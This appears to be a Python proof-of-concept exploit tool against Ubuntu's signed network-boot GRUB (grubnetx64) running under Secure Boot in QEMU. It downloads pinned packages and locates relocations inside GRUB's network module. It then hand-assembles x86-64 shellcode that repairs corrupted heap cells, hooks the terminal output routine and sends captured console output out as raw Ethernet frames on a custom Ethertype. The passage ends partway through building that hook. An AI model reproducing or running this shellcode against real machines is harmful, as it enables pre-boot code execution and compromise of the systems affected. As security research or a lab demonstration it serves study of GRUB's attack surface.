#!/usr/bin/env python3

import argparse, base64, gzip, hashlib, ipaddress, json, os, pwd, re, secrets, shutil, zlib
import select, signal, socket, stat, struct, subprocess, sys, tempfile, time
import urllib.error, urllib.request
from pathlib import Path


def colorize(value, style, stream=None):
    stream = sys.stdout if stream is None else stream
    if stream.isatty() and "NO_COLOR" not in os.environ and os.environ.get("TERM") != "dumb":
        return f"\x1b[{style}m{value}\x1b[0m"
    return value


REST_END = 448; REST_INDEX = 0; HEADER_LENGTH = 90; ENTRY_INDEX = 65
FREE_MAGIC = 0x2D3C2808; HEAL_MIN = 0x1000; HEAL_TO = 4
HEAL_DOWN = 8 << 20; HEAL_UP = 2 << 20
BEACON_CHALLENGE = b"G2B_EXEC" + b"\0" * 8
BEACON_ETHERTYPE = b"\x88\xb5"
OUTPUT_ETHERTYPE = b"\x88\xb6"
BROADCAST = b"\xff" * 6
SERVER_SEQUENCE = 0x11223344
OUTPUT_RING_SIZE = 256

TO_BSS_DELTA = 0xd1f8

_HOOK_STATE_BASE = OUTPUT_RING_SIZE + 0x20
META_WR_OFF     = _HOOK_STATE_BASE + 0x00
META_ACTIVE     = _HOOK_STATE_BASE + 0x02
META_SENDING    = _HOOK_STATE_BASE + 0x04
META_COUNT      = _HOOK_STATE_BASE + 0x05
META_FLUSH      = _HOOK_STATE_BASE + 0x06
META_ORIG_PUTCHAR = _HOOK_STATE_BASE + 0x08
META_TERM_HEAD  = _HOOK_STATE_BASE + 0x10
HOOK_META_SIZE  = 0x60

WR_OFF          = 0x28
SENDING         = 0x29

EMBEDDED = {
    "x86-b457801e-ubuntu-ovmf-tcg": {
        "accelerator":"tcg","alloc_magic":"0x6DB08FA4","forged_cells":"0x18A88",
        "grub_sha256":"b457801e0f4cfd77fe375ecf8dcf098786e540706d81f552c8e58949755c62e8",
        "machine":"pc-q35-noble","memory_mib":256,
        "mm_sha256":"d2fa8e52fddc99dad94a0009fee23cb2478c28373b777d50b2f784eb4e96f88e",
        "nic":"e1000",
        "ovmf_code_sha256":"1286f2a3217d09b374d05951355d7a561c8bacecd74845c8a1fbb71a48c0de8d",
        "ovmf_vars_sha256":"c1e6179062832cd469879b2b3fe95e700c0a9857c501e9c9d1403c547054bc04",
        "qemu_version":"8.2.2",
        "shim_sha256":"6fe6e1bcbe6cf6baec8e056d40361ca1aa715cc04ddcc2855351de060b84350b",
        "puts_delta": 183150,
        "stage_bytes": 415,
        "stage_sha256": "e73e9677f05ebfdc90632638d71b7dd26fc652a38c8e437e9e5edbd2b72c750d",
    },
    "x86-b457801e-ubuntu-ovmf-tcg-512m": {
        "accelerator":"tcg","alloc_magic":"0x6DB08FA4","forged_cells":"0x18A88",
        "grub_sha256":"b457801e0f4cfd77fe375ecf8dcf098786e540706d81f552c8e58949755c62e8",
        "machine":"pc-q35-noble","memory_mib":512,
        "mm_sha256":"d2fa8e52fddc99dad94a0009fee23cb2478c28373b777d50b2f784eb4e96f88e",
        "nic":"e1000",
        "ovmf_code_sha256":"1286f2a3217d09b374d05951355d7a561c8bacecd74845c8a1fbb71a48c0de8d",
        "ovmf_vars_sha256":"c1e6179062832cd469879b2b3fe95e700c0a9857c501e9c9d1403c547054bc04",
        "qemu_version":"8.2.2",
        "shim_sha256":"6fe6e1bcbe6cf6baec8e056d40361ca1aa715cc04ddcc2855351de060b84350b",
        "puts_delta": 183150,
        "stage_bytes": 415,
        "stage_sha256": "e73e9677f05ebfdc90632638d71b7dd26fc652a38c8e437e9e5edbd2b72c750d",
    },
    "x86-b457801e-pve-edk2-kvm": {
        "accelerator":"kvm","alloc_magic":"0x6DB08FA4","forged_cells":"0x18A88",
        "grub_sha256":"b457801e0f4cfd77fe375ecf8dcf098786e540706d81f552c8e58949755c62e8",
        "machine":"pc-q35-10.1","memory_mib":256,
        "mm_sha256":"d2fa8e52fddc99dad94a0009fee23cb2478c28373b777d50b2f784eb4e96f88e",
        "nic":"e1000",
        "ovmf_code_sha256":"b9815c282ced7ecbaddd305c22d1052d57880cd9936269c3b2ed0d3d4d12e26a",
        "ovmf_vars_sha256":"aee7b578c71beb42c66b4b7785df3b9f0113eaff4460024d87c9c3f6a3ce98ed",
        "qemu_version":"10.1.2",
        "shim_sha256":"6fe6e1bcbe6cf6baec8e056d40361ca1aa715cc04ddcc2855351de060b84350b",
        "puts_delta": 183150,
        "stage_bytes": 415,
        "stage_sha256": "e73e9677f05ebfdc90632638d71b7dd26fc652a38c8e437e9e5edbd2b72c750d",
    },
}

DEFAULT_PROFILE = "x86-b457801e-ubuntu-ovmf-tcg"
PREPARE_PACKAGES = (
    ("grub-efi-amd64-signed", "1.202.5+2.12-1ubuntu7.3", "8bd5cd99c3af82aab23af0f15f54c91799f343416412e122df661ef36a44a511"),
    ("shim-signed", "1.58+15.8-0ubuntu1", "ba9b5d80e5d886c30664f2bebfb5c2fcce3b9b40f16fc46cba49c19a91c8059c"),
    ("ovmf", "2024.02-2ubuntu0.10", "78a6a3a4ffa666f1cb25e9069e4ec9270b5ceac7987b6eefc2674bd3f58a1473"),
    ("linux-image-6.8.0-142-generic", "6.8.0-142.142", "51772494d46f23d0fad486c7bcd59e21727ec59b9b1894f9c6b4d61ca1899d3c"),
    ("busybox-static", "1:1.36.1-6ubuntu3.1", "944b2728f53ceb3916cec2c962873c9951e612408099601751db2a0a5d81e0ed"),
)
LAUNCHPAD_FILES = "https://launchpad.net/ubuntu/+archive/primary/+files/"
PREPARED_KERNEL_SHA256 = "cd5fcfd260b91782637b7b4e221a48e656358f6eef549602540e62380b6f2f2c"
PREPARED_INITRD_SHA256 = "cf5f1a8910c7f7924a43b6deab85240e030cea064c8ad0dc46a65fdcb6fb40fd"
VARS_PATCH_BASE_SHA256 = "a9b2b13aba3d4629593913471af7545bd8eef1d414f33cab4c86fff7d5bc09b9"
VARS_DELTA_B85 = (
    b"c-rmTeQaH29S86l{*aiMXqd)`WQIhI1~+2j5`+GMOIYx=!!3(OHwYRNgC^>9C`Lvm$=(`PW;W8%5*G(--CXHlFsNH$qHJAT@fwUm"
    b"EKwSRbsJ-A+U}m7$LHQ&#?-d=+`itr&*$c}=iau@Ip=qtbI*Og=d`AV>2;YB0000000000000000L+-nY@7WI000000000000000"
    b"09<00?`aQ%VSLZVDIcfK54`Pb2X6U!%jZ_E``$0M^uKZ_YzuYa-mpG2#qSMaZ=CKA8;Z~NgnPn{IJYUjRu^^`ziy7dza`YimeM#C"
    b"mVLDBvIk1bK6T`tdBc6zociwiuxin^y5F>h=Fk>jAC6O&cKS-c+w}e`SAYDrkDglodYJ#s<d5I~bzGw@aV=Zo`t2yLWyrj4XX5n5"
    b"QQB-PZe>f@7~73YP0xmfhm-!oU!>_!2rrMklAbTTlAQV1NMoN$N47Ujlm5Q&;Z^^<>5A3YKDKJ}!oR)eu0O0<o94%9D4k?O>2NYo"
    b"n7wmtO+MqcpDk|LSlfQExR=LT;Up=%GX5sbR&A2k&V|Bpk)&ziX`1f~U*EOsM?04sc;b#d4GXTn<I$@wwDzV^TgzO_LO*)P|5rbn"
    b"iqd7S-GWhS_hdYh>#DeRldVqH+Ps$PSN~J^l`n1Dv+Vw@N3Or?J0Dv-aNWbj=94$x{xaA06SH{C&SXil*5meSs>c-V<NK;&o3gKS"
    b";k<l9sG9TgRG&^W*Wm8ztU*Pe3D(Tqd2Pl%=Nz1&Z5la8wuhw5I`x*u1`Fz+`sKOzEpNHK_gM24Uwz=t<DoMg4;`U9KDy%ki8y~e"
    b"94m~5_NU==sIASH#xZY>7qTqtPjUL|d)MB!^jp2HKYZcw#UJdyrg!XRt$ldK+h5#099}FfuP}n?Da|MUwft<`dbHx@f8*Urd|q2S"
    b"P+DI1MeC9qWnK0+hnlyX?AV=coleH-bevYMxZ&o<e*fjRHMcIj{Ko6<{zzNc8b^x_@mSpy`^=7!-jjy3>+*NLy01Bu+Rrxb%V!?<"
    b"rJ2W)Llv|+9I}nG3$<7=PP^U3M`x+lyW<%9$#5uErzh+W55@TnaX<CM9@ZKT$FcFVVXXc7!e~d?aB}W1VWhHSuVI>;ePyhl6%M&a"
    b"zBKUDQ#U`@`r|WK_3q0(`1$PnXrQ8cCLwD*7nQB&iBdh+k5bQL(_YWlkA{qnWGZ;pdiPgY?|cP)cxl<1ca&<r>!O-J9-8B0|19_7"
    b"<RAG_3!AmBXDhDj`OJO!+Ol;$UaITQMy+dA_vWz*Uz7bk<je$WKUD13&t$6qLuKoKtW^Kph3X$Hp1}&stq)D{oYoWehVAkB*7%5L"
    b"roq0j=+jHq&3kJ{%kp<UePwOKt1I(Eec>lx$*+6*mcO^$)G&YF_JyBako_}OU+H{Wc^w8r);jDfTZiW^)ZvM^q>Z65Zuc9%u{C~e"
    b"y08voRUp^3^fNzL{Drn#8|N+g^VK^CvyMY2+7AXRsP9CN@gzgr&lf&HE!+9Pq4}Y0*^SS9==9aAU)me%S4h$i#CA6n`%Va(8=E%e"
    b"x^kV}ohQ1xI)B^U-M@MJwtI7({rA;vY|Nb~etUjLL*url`dml<)MV{R#;kp|bMgPk0;VRFswfx#WYvzpr>+=T`@y&8S~i>UeWuE;"
    b"e@x4MzErM%OvC$y>mROvRAIkz{loPS*FRkUaQ)-bxc(tGk(<o*++^~(MP6<pw~$-NE#ww*3%P~dLT(|qkXy(t<Q8&^amMTQnRAPt"
    b"i|)7iRh(;$&kJ|n9FAlDr{d#a*c%=#{;ak1mxcSzdPb?*@XN``{@7+sO_<buNYkBVl+SdYtBOqL<OJ(5P(eQ_pX>Z?R&$++^@V{j"
    b"{m0?tvz_y@9odd-N46u|k?qKKWIM7Q*^X>Swj<k_)7j2+-7DaJ7x%kV`~L||HWL|=iO57`A~F$~h)hH#A`_8`%;8L=T_!RoGm&<g"
    b"NL6Mc?U&&FF757jalecEUCQ3?(mt)nApigX00000000000000000000000000000000000000000000000000000000000000000"
    b"0000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000"
    b"0000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000"
    b"0000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000"
    b"0000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000"
    b"0000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000"
    b"0000000000000000000008G@s0m+!jx&"
)


class ProtocolError(Exception): pass


def sha256_bytes(data): return hashlib.sha256(data).hexdigest()
def sha256_file(path): return sha256_bytes(Path(path).read_bytes())


def _cpio_entry(name, data, mode, inode):
    encoded = name.encode() + b"\0"
    fields = (inode, mode, 0, 0, 1, 0, len(data), 0, 0, 0, 0, len(encoded), 0)
    header = b"070701" + b"".join(f"{value:08x}".encode() for value in fields)
    entry = header + encoded
    entry += b"\0" * (-len(entry) % 4)
    entry += data
    return entry + b"\0" * (-len(data) % 4)


def build_initrd(busybox):
    init = (b"#!/bin/sh\n"
            b"export PATH=/bin:/sbin\n"
            b"mount -t proc proc /proc 2>/dev/null\n"
            b"for arg in $(cat /proc/cmdline); do\n"
            b"  case \"$arg\" in g2b.session=*) session=${arg#g2b.session=} ;; esac\n"
            b"done\n"
            b"echo G2B_OS_HANDOFF_OK:${session:-missing}\n"
            b"poweroff -f\n")
    entries = [(".", b"", stat.S_IFDIR | 0o755),
               ("bin", b"", stat.S_IFDIR | 0o755),
               ("dev", b"", stat.S_IFDIR | 0o755),
               ("proc", b"", stat.S_IFDIR | 0o755),
               ("sys", b"", stat.S_IFDIR | 0o755),
               ("init", init, stat.S_IFREG | 0o755),
               ("bin/busybox", busybox, stat.S_IFREG | 0o755)]
    entries.extend((f"bin/{name}", b"busybox", stat.S_IFLNK | 0o777)
                   for name in ("sh", "cat", "mount", "poweroff"))
    archive = b"".join(_cpio_entry(name, data, mode, index + 1)
                       for index, (name, data, mode) in enumerate(entries))
    archive += _cpio_entry("TRAILER!!!", b"", stat.S_IFREG, len(entries) + 1)
    return gzip.compress(archive, compresslevel=9, mtime=0)


def build_profile_vars(stock):
    if sha256_bytes(stock) != VARS_PATCH_BASE_SHA256:
        raise ProtocolError("stock OVMF variables hash mismatch")
    delta = zlib.decompress(base64.b85decode(VARS_DELTA_B85))
    if len(delta) != len(stock):
        raise ProtocolError("OVMF variables patch length mismatch")
    result = bytes(left ^ right for left, right in zip(stock, delta))
    if sha256_bytes(result) != EMBEDDED[DEFAULT_PROFILE]["ovmf_vars_sha256"]:
        raise ProtocolError("OVMF variables reconstruction failed")
    return result


def verify_prepared_assets(directory, profile):
    names = {
        "grub_sha256": "grubnetx64.efi.signed.ubuntu",
        "ovmf_code_sha256": "OVMF_CODE_4M.secboot.fd.ubuntu",
        "ovmf_vars_sha256": "OVMF_VARS_4M.ms.fd.ubuntu",
        "shim_sha256": "shimx64.efi.signed.latest.ubuntu",
        "mm_sha256": "mmx64.efi.ubuntu",
    }
    for key, name in names.items():
        path = directory / name
        if not path.is_file() or sha256_file(path) != profile[key]:
            raise ProtocolError(f"prepared asset mismatch: {name}")
    for name, expected in (("vmlinuz", PREPARED_KERNEL_SHA256),
                           ("initrd.img", PREPARED_INITRD_SHA256)):
        path = directory / name
        if not path.is_file() or (expected and sha256_file(path) != expected):
            raise ProtocolError(f"prepared asset mismatch: {name}")


def launchpad_download(package, version, stage):
    bare = version.split(":", 1)[-1]
    for arch in ("amd64", "all"):
        name = f"{package}_{bare}_{arch}.deb"
        archive = stage / name
        try:
            with urllib.request.urlopen(LAUNCHPAD_FILES + name, timeout=120) as response, \
                    archive.open("wb") as output:
                shutil.copyfileobj(response, output)
            return archive
        except urllib.error.HTTPError as error:
            archive.unlink(missing_ok=True)
            if error.code != 404:
                raise ProtocolError(f"Launchpad download failed: {name}: HTTP {error.code}")
        except OSError as error:
            archive.unlink(missing_ok=True)
            raise ProtocolError(f"Launchpad download failed: {name}: {error}")
    raise ProtocolError(f"package not found on Launchpad: {package}={version}")


def prepare_assets(directory, profile_id):
    if profile_id not in (DEFAULT_PROFILE, "x86-b457801e-ubuntu-ovmf-tcg-512m"):
        raise ProtocolError("prepare supports the Ubuntu OVMF profiles")
    for program in ("apt-get", "dpkg-deb"):
        if shutil.which(program) is None:
            raise ProtocolError(f"missing program: {program}")
    profile = load_profile(profile_id)
    directory = directory.resolve()
    if directory.exists():
        verify_prepared_assets(directory, profile)
        print(f"assets verified: {directory}")
        return
    directory.parent.mkdir(parents=True, exist_ok=True)
    with tempfile.TemporaryDirectory(prefix=".grub2boot-prepare-", dir=directory.parent) as temporary:
        stage = Path(temporary)
        extracted = {}
        for package, version, expected in PREPARE_PACKAGES:
            print(f"download: {package}={version}", flush=True)
            before = set(stage.glob("*.deb"))
            apt = subprocess.run(["apt-get", "download", f"{package}={version}"], cwd=stage)
            files = set(stage.glob("*.deb")) - before
            if apt.returncode != 0 or len(files) != 1:
                for leftover in files:
                    leftover.unlink()
                print(f"download: {package}={version} from Launchpad", flush=True)
                files = {launchpad_download(package, version, stage)}
            archive = files.pop()
            if sha256_file(archive) != expected:
                raise ProtocolError(f"package hash mismatch: {package}")
            target = stage / package
            subprocess.run(["dpkg-deb", "-x", str(archive), str(target)], check=True)
            extracted[package] = target
        paths = {
            "grubnetx64.efi.signed.ubuntu": extracted["grub-efi-amd64-signed"] / "usr/lib/grub/x86_64-efi-signed/grubnetx64.efi.signed",
            "shimx64.efi.signed.latest.ubuntu": extracted["shim-signed"] / "usr/lib/shim/shimx64.efi.signed.latest",
            "mmx64.efi.ubuntu": extracted["shim-signed"] / "usr/lib/shim/mmx64.efi",
            "OVMF_CODE_4M.secboot.fd.ubuntu": extracted["ovmf"] / "usr/share/OVMF/OVMF_CODE_4M.secboot.fd",
            "vmlinuz": extracted["linux-image-6.8.0-142-generic"] / "boot/vmlinuz-6.8.0-142-generic",
        }
        ready = stage / "ready"
        ready.mkdir()
        for name, source in paths.items():
            shutil.copyfile(source, ready / name)
        stock_vars = (extracted["ovmf"] / "usr/share/OVMF/OVMF_VARS_4M.ms.fd").read_bytes()
        (ready / "OVMF_VARS_4M.ms.fd.ubuntu").write_bytes(build_profile_vars(stock_vars))
        busybox = (extracted["busybox-static"] / "usr/bin/busybox").read_bytes()
        (ready / "initrd.img").write_bytes(build_initrd(busybox))
        verify_prepared_assets(ready, profile)
        os.replace(ready, directory)
    print(f"assets prepared: {directory}")



def load_profile(pid):
    if pid not in EMBEDDED:
        raise ProtocolError(f"unknown profile: {pid}")
    return EMBEDDED[pid]


def verify_profile(pf, grub, firmware, accelerator, machine, memory_mib, nic):
    for k, v in (("grub_sha256", sha256_file(grub)),
                 ("ovmf_code_sha256", sha256_file(firmware)),
                 ("accelerator", accelerator), ("machine", machine),
                 ("memory_mib", memory_mib), ("nic", nic)):
        if pf.get(k) != v: raise ProtocolError(f"profile mismatch: {k}")


def verify_assets(pf, args):
    for k, p in (("ovmf_vars_sha256", args.vars),
                 ("shim_sha256", args.shim), ("mm_sha256", args.mm)):
        if sha256_file(p) != pf[k]: raise ProtocolError(f"mismatch: {k}")
    ver = subprocess.check_output([args.qemu_bin, "--version"], text=True).splitlines()[0]
    if f"version {pf['qemu_version']}" not in ver:
        raise ProtocolError(f"QEMU version mismatch: {ver}")
    if pf["accelerator"] == "kvm" and not (
        os.access("/dev/kvm", os.R_OK) and os.access("/dev/kvm", os.W_OK)):
        raise ProtocolError("KVM requires accessible /dev/kvm")



def _pe_sections(image):
    pe = struct.unpack_from("<I", image, 0x3C)[0]; coff = pe + 4
    count = struct.unpack_from("<H", image, coff + 2)[0]
    start = coff + 20 + struct.unpack_from("<H", image, coff + 16)[0]
    sections = {}
    for i in range(count):
        off = start + i * 40
        name = image[off:off + 8].rstrip(b"\0").decode()
        vs, va, rs, ro = struct.unpack_from("<IIII", image, off + 8)
        sections[name] = (ro, rs, va, vs)
    return sections

def _elf_sections(elf):
    table = struct.unpack_from("<Q", elf, 0x28)[0]
    entry_size, count, names_idx = struct.unpack_from("<HHH", elf, 0x3A)
    sections = []
    for i in range(count):
        values = struct.unpack_from("<IIQQQQIIQQ", elf, table + i * entry_size)
        sections.append({"name_offset": values[0], "offset": values[4], "size": values[5]})
    names = sections[names_idx]["offset"]
    for s in sections:
        start = names + s["name_offset"]
        s["name"] = elf[start:elf.index(b"\0", start)].decode("latin1")
    return sections

def derive(image):
    raw, size, _, _ = _pe_sections(image)["mods"]
    cursor = raw
    while True:
        embedded = image.find(b"\x7fELF", cursor, raw + size)
        if embedded < 0: raise ProtocolError("send_ethernet_packet not found")
        cursor = embedded + 1; elf = image[embedded:]
        if len(elf) < 0x40 or elf[4] != 2: continue
        try:
            sec = {s["name"]: s for s in _elf_sections(elf)}
            syms = sec[".symtab"]; strs = sec[".strtab"]
            text = sec[".text"]; relas = sec[".rela.text"]
        except (KeyError, ProtocolError, struct.error, ValueError): continue

        def _sym(i):
            vals = struct.unpack_from("<IBBHQQ", elf, syms["offset"] + i * 24)
            start = strs["offset"] + vals[0]
            name = elf[start:elf.index(b"\0", start)].decode("latin1")
            return name, vals[3], vals[4]

        send_value = None
        for i in range(syms["size"] // 24):
            n, s, v = _sym(i)
            if n == "send_ethernet_packet" and s: send_value = v; break
        if send_value is None: continue

        window = send_value + 0xEE
        internal, external, mm_slots, ml_slots = [], [], [], []
        nba_slots, nbf_slots, gxp_slots = [], [], []
        for i in range(relas["size"] // 24):
            loc, info, _ = struct.unpack_from("<QQq", elf, relas["offset"] + i * 24)
            n, s, v = _sym(info >> 32)
            if n == "grub_memmove": mm_slots.append(loc)
            if n == "grub_malloc": ml_slots.append(loc)
            if n == "grub_netbuff_alloc": nba_slots.append(loc)
            if n == "grub_netbuff_free": nbf_slots.append(loc)
            if n == "grub_xputs": gxp_slots.append(loc)
            if window <= loc < window + REST_END:
                if s: internal.append((loc - window, (v - window) & 0xFFFFFFFF))
                else: external.append(loc - window)

        mm_cands = [loc - window for loc in mm_slots if not window <= loc < window + REST_END]
        ml_cands = [loc - window for loc in ml_slots if not window <= loc < window + REST_END]
        nba_cands = [loc - window for loc in nba_slots if not window <= loc < window + REST_END]
        nbf_cands = [loc - window for loc in nbf_slots if not window <= loc < window + REST_END]
        gxp_cands = [loc - window for loc in gxp_slots if not window <= loc < window + REST_END]
        if not mm_cands: raise ProtocolError("intact grub_memmove relocation not found")
        mm_slot = min(mm_cands, key=abs)
        ml_slot = min(ml_cands, key=abs) if ml_cands else -1
        nb_alloc_slot = min(nba_cands, key=abs) if nba_cands else -1
        nb_free_slot = min(nbf_cands, key=abs) if nbf_cands else -1
        xputs_slot = min(gxp_cands, key=abs) if gxp_cands else -1

        file_off = embedded + text["offset"] + window
        source = image[file_off:file_off + REST_END]
        if len(source) != REST_END: raise ProtocolError("truncated restore window")
        return source, internal, external, mm_slot, ml_slot, send_value, nb_alloc_slot, nb_free_slot, xputs_slot



def _rel8(code, loc, tgt):
    disp = tgt - loc - 2
    if not -128 <= disp < 128: raise ProtocolError("branch out of range")
    code[loc + 1] = disp & 0xFF

def build_stage(internal, external, mm_slot, forged_cells, alloc_magic):
    dd = REST_END + 5 - REST_INDEX
    code = bytearray()
    code += b"\xe8\x00\x00\x00\x00\x59\x66\xba\xe9\x00\xb0\x43\xee"
    code += b"\x49\x89\xcc\x49\x89\xfe\x49\x89\xf7"
    code += b"\x48\x8d\x3d" + struct.pack("<i", -(REST_END + len(code) + 7 + HEAL_DOWN))
    code += b"\x48\x80\xe7\xf8\x45\x31\xc0\x41\xba" + struct.pack("<I", (HEAL_DOWN + HEAL_UP) // 8)
    lp = len(code)
    code += b"\x48\x81\x7f\x10" + struct.pack("<I", FREE_MAGIC)
    jf = len(code); code += b"\x75\x00"
    code += b"\x48\x8b\x47\x08\x48\x3d" + struct.pack("<I", HEAL_MIN)
    js_ = len(code); code += b"\x76\x00"
    jh = len(code); code += b"\xeb\x00"
    ca = len(code)
    code += b"\x48\x81\x7f\x10" + struct.pack("<I", alloc_magic)
    ja = len(code); code += b"\x75\x00"
    code += b"\x48\x81\x7f\x08" + struct.pack("<I", forged_cells)
    jz = len(code); code += b"\x75\x00"
    hl = len(code)
    code += b"\x48\xc7\x47\x08" + struct.pack("<I", HEAL_TO)
    code += b"\x41\xff\xc0"
    ns_ = len(code)
    code += b"\x48\x83\xc7\x08\x49\xff\xca"
    jl = len(code); code += b"\x75\x00"
    for loc, tgt in ((jf, ca), (js_, ns_), (jh, hl), (ja, ns_), (jz, ns_), (jl, lp)):
        _rel8(code, loc, tgt)
    code += b"\xb0\x48\xee\x41\x0f\xb6\xc0\x3c\x0f"
    cl = len(code); code += b"\x76\x02\xb0\x0f"
    code[cl + 1] = len(code) - cl - 2; code += b"\x04\x30\xee"
    code += b"\x49\x8b\x3e"
    code += b"\xc7\x07\xff\xff\xff\xff\x66\xc7\x47\x04\xff\xff"
    code += b"\x41\x8b\x47\x24\x89\x47\x06"
    code += b"\x66\xba\xe9\x00\xee"
    code += b"\x66\x41\x8b\x47\x28\x66\x89\x47\x0a"
    code += b"\x66\xc7\x47\x0c\x88\xb5"
    code += b"\xc7\x47\x0e\x47\x32\x42\x5f\xc7\x47\x12\x45\x58\x45\x43"
    code += b"\x0f\x31\x89\x47\x1e\x89\x57\x22"
    code += b"\x48\xc7\x47\x16\x00\x00\x00\x00\x48\x8b\x47\x0e"
    code += b"\x48\x33\x47\x1e\x48\xc1\xc8\x11\x48\x89\x47\x26"
    code += b"\x48\x31\xc0"
    code += b"\x48\x89\x47\x2e\x48\x89\x47\x36\x66\xc7\x47\x3a\x00\x00"
    code += b"\x49\x89\x7e\x08\x48\x8d\x47\x3c\x49\x89\x46\x10"
    code += b"\x49\x8b\x47\x18\x48\x8b\x40\x28"
    code += b"\x4c\x89\xff\x4c\x89\xf6"
    code += b"\x49\x89\xe5\x48\x83\xe4\xf0\xff\xd0\x4c\x89\xec"
    code += b"\xb9\x00\x00\x40\x00\xff\xc9\x75\xfc"
    code += b"\x66\xba\xe9\x00\x85\xc0"
    je = len(code); code += b"\x75\x00"
    code += b"\xb0\x42\xee"
    jc = len(code); code += b"\xeb\x00"
    er = len(code)
    code += b"\x41\x89\xc3\xb0\x45\xee"
    code += b"\x44\x89\xd8\x24\x0f\x04\x30\xee"
    co = len(code)
    _rel8(code, je, er); _rel8(code, jc, co)
    code += b"\x4c\x89\xe1"
    code += b"\x48\x89\xcf\x48\x81\xef" + struct.pack("<I", dd)
    code += b"\x48\x89\xce"
    sp = len(code); code += b"\x48\x81\xc6\x00\x00\x00\x00"
    code += b"\x8b\x97" + struct.pack("<i", mm_slot)
    for offset in external:
        code += b"\x89\x96" + struct.pack("<i", offset)
    for offset, target in internal:
        st = target if target < 0x80000000 else target - 0x100000000
        code += b"\x89\xfa\x81\xc2" + struct.pack("<i", st)
        code += b"\x89\x96" + struct.pack("<i", offset)
    code += b"\x66\xba\xe9\x00"
    code += b"\xb9" + struct.pack("<I", REST_END - REST_INDEX)
    code += b"\xf3\xa4\xb0\x44\xee\x31\xc0\xc3"
    code[sp + 3:sp + 7] = struct.pack("<I", len(code) - 5)
    return bytes(code)



HOOK_CODE_OFFSET = OUTPUT_RING_SIZE + HOOK_META_SIZE
OUTPUT_ETHERTYPE_INT = 0xB688
META_SEND    = OUTPUT_RING_SIZE + 0x00
META_CARD    = OUTPUT_RING_SIZE + 0x08
META_NBA     = OUTPUT_RING_SIZE + 0x10
META_MALLOC   = OUTPUT_RING_SIZE + 0x18
META_RING_BASE = OUTPUT_RING_SIZE + 0x20
FRAME_CODE_OFF = 512
NB_OFF         = 640
DATA_OFF       = 704
DATA_HEAD      = 22
DATA_CAP       = 256
DATA_STR       = DATA_OFF + DATA_HEAD
ALLOC_SIZE     = 1024


def _r12(op, off, modrm, rex=0x49, imm=b""):
    """Encode an r12-relative instruction with a 32-bit displacement."""
    return bytes([rex, op, modrm, 0x24]) + struct.pack("<i", off) + imm


def build_preamble(send_value, ml_slot, puts_delta, nb_alloc_slot=-1, nb_free_slot=-1,
                   xputs_slot=-1, to_delta=TO_BSS_DELTA, ring_start=0,
                   hook_rbx_offset=0, hook_len=0,
                   frame_rbx_offset=867, frame_len_a=0, frame_len_b=0,
                   session_word=0x314F3247):
    """The pinned image places grub_term_outputs at grub_xputs + TO_BSS_DELTA."""
    GOT_BASE = -0xA2

    code = bytearray()

    code += b"\x57\x56"
    code += b"\xe8\x00\x00\x00\x00\x5b"

    code += b"\xbf" + struct.pack("<I", ALLOC_SIZE)
    code += b"\x48\x8b\x93" + struct.pack("<i", GOT_BASE + ml_slot)
    code += b"\xff\xd2"
    code += b"\x49\x89\xc4"

    code += b"\x41\xc6\x44\x24\x28\x00"
    code += b"\x41\xc6\x44\x24\x29\x00"

    code += b"\x48\x8b\x34\x24"
    code += _r12(0x89, META_CARD, 0xb4)
    code += b"\x48\x8b\x46\x18"
    code += b"\x48\x8b\x40\x28"
    code += _r12(0x89, META_SEND, 0x84)

    code += b"\x48\x8b\x83" + struct.pack("<i", GOT_BASE + ml_slot)
    code += _r12(0x89, META_MALLOC, 0x84)

    if nb_alloc_slot != -1:
        code += b"\x48\x8b\x83" + struct.pack("<i", GOT_BASE + nb_alloc_slot)
        code += _r12(0x89, META_NBA, 0x84)

    code += _r12(0x8d, NB_OFF, 0xbc)
    code += _r12(0x8d, DATA_OFF, 0x84)
    code += b"\x48\x89\x07"
    code += b"\x48\x89\x47\x08"
    code += b"\x48\x83\xc0\x3c"
    code += b"\x48\x89\x47\x10"
    code += b"\x48\x89\x47\x18"

    code += _r12(0x8d, DATA_OFF, 0xbc)
    code += b"\x48\xc7\x07\xff\xff\xff\xff"
    code += b"\x66\xc7\x47\x0c\x88\xb6"
    code += b"\x8b\x46\x24"
    code += b"\x66\x8b\x4e\x28"
    code += b"\x89\x47\x06"
    code += b"\x66\x89\x4f\x0a"

    code += b"\x48\xb8" + struct.pack("<Q", session_word)
    code += b"\x48\x89\x47\x0e"

    if hook_len:
        code += b"\x48\x8d\xb3" + struct.pack("<i", hook_rbx_offset)
        code += _r12(0x8d, HOOK_CODE_OFFSET, 0xbc)
        code += b"\x48\xb9" + struct.pack("<Q", hook_len)
        code += b"\xfc\xf3\xa4"

    if frame_len_a:
        code += b"\x48\x8d\xb3" + struct.pack("<i", frame_rbx_offset)
        code += _r12(0x8d, FRAME_CODE_OFF, 0xbc)
        code += b"\x48\xb9" + struct.pack("<Q", frame_len_a)
        code += b"\xfc\xf3\xa4"

    if xputs_slot != -1:
        code += b"\x4c\x8d\xbb" + struct.pack("<i", GOT_BASE + xputs_slot)
        code += b"\x4f\x8b\x3f"
        code += b"\x49\x81\xc7" + struct.pack("<I", to_delta)
        code += b"\x4d\x8b\x3f"
        code += b"\x4d\x85\xff"
        jz_term = len(code); code += b"\x0f\x84\x00\x00\x00\x00"
        code += b"\x49\x8b\x57\x28"
        code += _r12(0x89, META_ORIG_PUTCHAR, 0x94)
        code += _r12(0x89, META_TERM_HEAD, 0xbc)
        code += _r12(0x8d, HOOK_CODE_OFFSET, 0x84)
        code += b"\x49\x89\x47\x28"
        code += _r12(0xc6, META_ACTIVE, 0x84)
        code += b"\x01"
        term_done = len(code)
        struct.pack_into("<i", code, jz_term + 2, term_done - (jz_term + 6))

    code += b"\x5e\x5f"
    preamble_end = 65 + len(code) + 5
    code += b"\xe9" + struct.pack("<i", 358 - preamble_end)
    return bytes(code)


def _build_capture_hook():
    """putchar takes a terminal and glyph; r12+0x28/0x29 hold the hook state."""
    h = bytearray()
    h += b"\x41\x54"
    h += b"\xe8\x00\x00\x00\x00"
    h += b"\x58"
    h += b"\x48\x2d" + struct.pack("<I", 0x167)
    h += b"\x49\x89\xc4"

    h += b"\x57\x56"
    h += b"\x41\xff\x94\x24" + struct.pack("<i", META_ORIG_PUTCHAR)
    h += b"\x5e\x5f"

    h += b"\x41\x80\x7c\x24" + struct.pack("<b", SENDING) + b"\x00"
